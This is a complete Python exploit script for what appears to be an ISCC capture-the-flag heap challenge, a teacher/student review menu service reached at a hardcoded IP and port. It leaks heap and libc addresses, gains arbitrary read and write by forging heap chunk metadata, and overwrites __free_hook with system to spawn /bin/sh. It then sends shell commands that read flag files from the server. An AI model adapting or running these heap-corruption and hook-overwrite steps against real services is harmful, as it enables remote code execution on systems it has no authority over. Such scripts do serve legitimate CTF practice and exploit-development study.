#!/usr/bin/env python3
import os
import re
import socket
import struct
import sys
import time


HOST = os.environ.get("HOST", "39.96.193.120")
PORT = int(os.environ.get("PORT", "10008"))
TIMEOUT = float(os.environ.get("TIMEOUT", "8"))

MALLOC_HOOK = 0x1ecb70
FREE_HOOK = 0x1eee48
SYSTEM = 0x52290


def p32(x):
    return struct.pack("<I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)


def u64(b):
    return struct.unpack("<Q", b.ljust(8, b"\x00"))[0]


class IO:
    def __init__(self, host, port, timeout=TIMEOUT):
        self.s = socket.create_connection((host, port), timeout)
        self.s.settimeout(timeout)
        self.buf = b""

    def recv(self, n=4096):
        return self.s.recv(n)

    def recvuntil(self, delim):
        while delim not in self.buf:
            chunk = self.s.recv(4096)
            if not chunk:
                raise EOFError(f"recvuntil EOF before {delim!r}, have {self.buf!r}")
            self.buf += chunk
        idx = self.buf.index(delim) + len(delim)
        out = self.buf[:idx]
        self.buf = self.buf[idx:]
        return out

    def recvn(self, n):
        while len(self.buf) < n:
            chunk = self.s.recv(4096)
            if not chunk:
                raise EOFError(f"recvn EOF need {n}, have {len(self.buf)}")
            self.buf += chunk
        out = self.buf[:n]
        self.buf = self.buf[n:]
        return out

    def recvrepeat(self, wait=0.2, rounds=6):
        out = b""
        old = self.s.gettimeout()
        try:
            self.s.settimeout(wait)
            for _ in range(rounds):
                try:
                    chunk = self.s.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                out += chunk
        finally:
            self.s.settimeout(old)
        return out

    def send(self, data):
        self.s.sendall(data)

    def sendline(self, data):
        self.s.sendall(data + b"\n")

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


def log(msg):
    print(msg, flush=True)


io = IO(HOST, PORT)


def ru(s):
    return io.recvuntil(s)


def choice(c):
    ru(b"choice>> ")
    io.sendline(str(c).encode())


def init_role(r=0):
    ru(b"role: <0.teacher/1.student>: ")
    io.sendline(str(r).encode())


def switch_role(r):
    choice(5)
    ru(b"role: <0.teacher/1.student>: ")
    io.sendline(str(r).encode())


def add_student(q=1):
    choice(1)
    ru(b"enter the number of questions: ")
    io.sendline(str(q).encode())
    ru(b"finish")


def write_review_new(idx, size, data):
    assert len(data) == size
    choice(3)
    ru(b"which one? > ")
    io.send(str(idx).encode() + b" ")
    ru(b"please input the size of comment: ")
    io.send(str(size).encode() + b" ")
    ru(b"enter your comment:")
    io.send(data)
    ru(b"finish")


def write_review_existing(idx, data):
    choice(3)
    ru(b"which one? > ")
    io.send(str(idx).encode() + b" ")
    ru(b"enter your comment:")
    io.send(data)
    ru(b"finish")


def delete_student(idx):
    choice(4)
    ru(b"which student id to choose?")
    io.sendline(str(idx).encode())
    ru(b"Say goodbye")


def change_id(idx):
    choice(6)
    ru(b"input your id: ")
    io.sendline(str(idx).encode())
    ru(b"hello, student")


def pray():
    choice(3)
    ru(b"finish")


def score_all():
    choice(2)
    ru(b"finish")


def reward_leak_then_inc(idx, addr_func):
    change_id(idx)
    choice(2)
    data = ru(b"add 1 to wherever you want! addr: ")
    m = re.search(rb"reward! (0x[0-9a-fA-F]+)", data)
    if not m:
        raise RuntimeError(f"reward leak not found in {data!r}")
    leak = int(m.group(1), 16)
    addr = addr_func(leak)
    io.send(str(addr).encode() + b"X\n")
    ru(b"no reviewing yet!")
    return leak, addr


def check_review(idx, n):
    change_id(idx)
    choice(2)
    ru(b"here is the review:")
    io.recvuntil(b"\n")
    return io.recvn(n)


def make_s1(i1_addr, review_ptr=0, size=0, score=0, questions=1):
    payload = p64(i1_addr) + p64(0) + p64(0) + p32(0) + p32(0)
    payload += p64(0) + p64(0x21)
    payload += p32(questions) + p32(score) + p64(review_ptr) + p32(size) + p32(0)
    return payload.ljust(0xF0, b"\x00")


def main():
    init_role(0)
    add_student(1)
    write_review_new(0, 0xF0, b"A" * 0xF0)
    for _ in range(1, 7):
        add_student(1)

    switch_role(1)
    for i in range(7):
        if i:
            change_id(i)
        pray()

    switch_role(0)
    score_all()

    def addr_from_s4(leak_s4):
        heap = leak_s4 - 0x4E0
        return heap + 0x2D0 + 8 + 1

    switch_role(1)
    leak_s4, inc_addr = reward_leak_then_inc(4, addr_from_s4)
    heap = leak_s4 - 0x4E0
    s0 = heap + 0x2A0
    i0 = heap + 0x2D0
    a = heap + 0x2F0
    s1 = heap + 0x3F0
    i1 = heap + 0x420
    s4 = heap + 0x4E0
    s5 = heap + 0x530
    i5 = heap + 0x560
    s6 = heap + 0x580
    i6 = heap + 0x5B0
    r = heap + 0x5D0
    log(f"[+] heap={heap:#x} s0={s0:#x} i0={i0:#x} a={a:#x} s1={s1:#x} i1={i1:#x} s4={s4:#x} s5={s5:#x} i5={i5:#x} s6={s6:#x} i6={i6:#x} r={r:#x} inc={inc_addr:#x}")

    switch_role(0)

    def set_target(addr, size, score=0):
        write_review_existing(0, make_s1(i1, addr, size, score=score))

    def arb_write(addr, data):
        set_target(addr, len(data), score=0)
        write_review_existing(1, data)

    def arb_read(addr, size):
        set_target(addr, size, score=0)
        switch_role(1)
        out = check_review(1, size)
        switch_role(0)
        return out

    set_target(0, 0, score=0)

    write_review_new(5, 0x3F0, b"R" * 0x3F0)
    write_review_new(6, 0xF0, b"G" * 0xF0)
    log(f"[+] large chunk r={r:#x}")

    arb_write(i6 + 4, p32(0) + p64(r) + p32(0x20) + p32(0))
    arb_write(r - 8, p64(0x421))
    arb_write(r + 0x410, p64(0x420) + p64(0x21))
    arb_write(r + 0x430, p64(0) + p64(0x21))

    delete_student(5)
    switch_role(1)
    leak = check_review(6, 0x20)
    unsorted = u64(leak[:8])
    switch_role(0)
    log(f"[+] unsorted leak={unsorted:#x} raw={leak[:16].hex()}")

    libc_base = unsorted - (MALLOC_HOOK + 0x70)
    free_hook = libc_base + FREE_HOOK
    system = libc_base + SYSTEM
    log(f"[+] libc_base={libc_base:#x} free_hook={free_hook:#x} system={system:#x}")

    arb_write(free_hook, p64(system))
    arb_write(a, b"/bin/sh\x00")
    arb_write(i6 + 8, p64(a) + p32(8) + p32(0))
    delete_student(6)

    io.sendline(b"cat /flag* 2>/dev/null; cat flag 2>/dev/null; cat /home/ctf/flag 2>/dev/null; cat /ctf/flag 2>/dev/null; echo __END__")
    out = io.recvuntil(b"__END__")
    text = out.decode(errors="ignore")
    print(text)
    m = re.search(r"(ISCC\{[^}\r\n]+\})", text)
    if m:
        flag = m.group(1)
        with open("flag.txt", "w", encoding="utf-8") as f:
            f.write(flag + "\n")
        log(f"[+] flag={flag}")
    else:
        log("[-] flag not found in output")


if __name__ == "__main__":
    try:
        main()
    finally:
        try:
            time.sleep(0.1)
        finally:
            io.close()
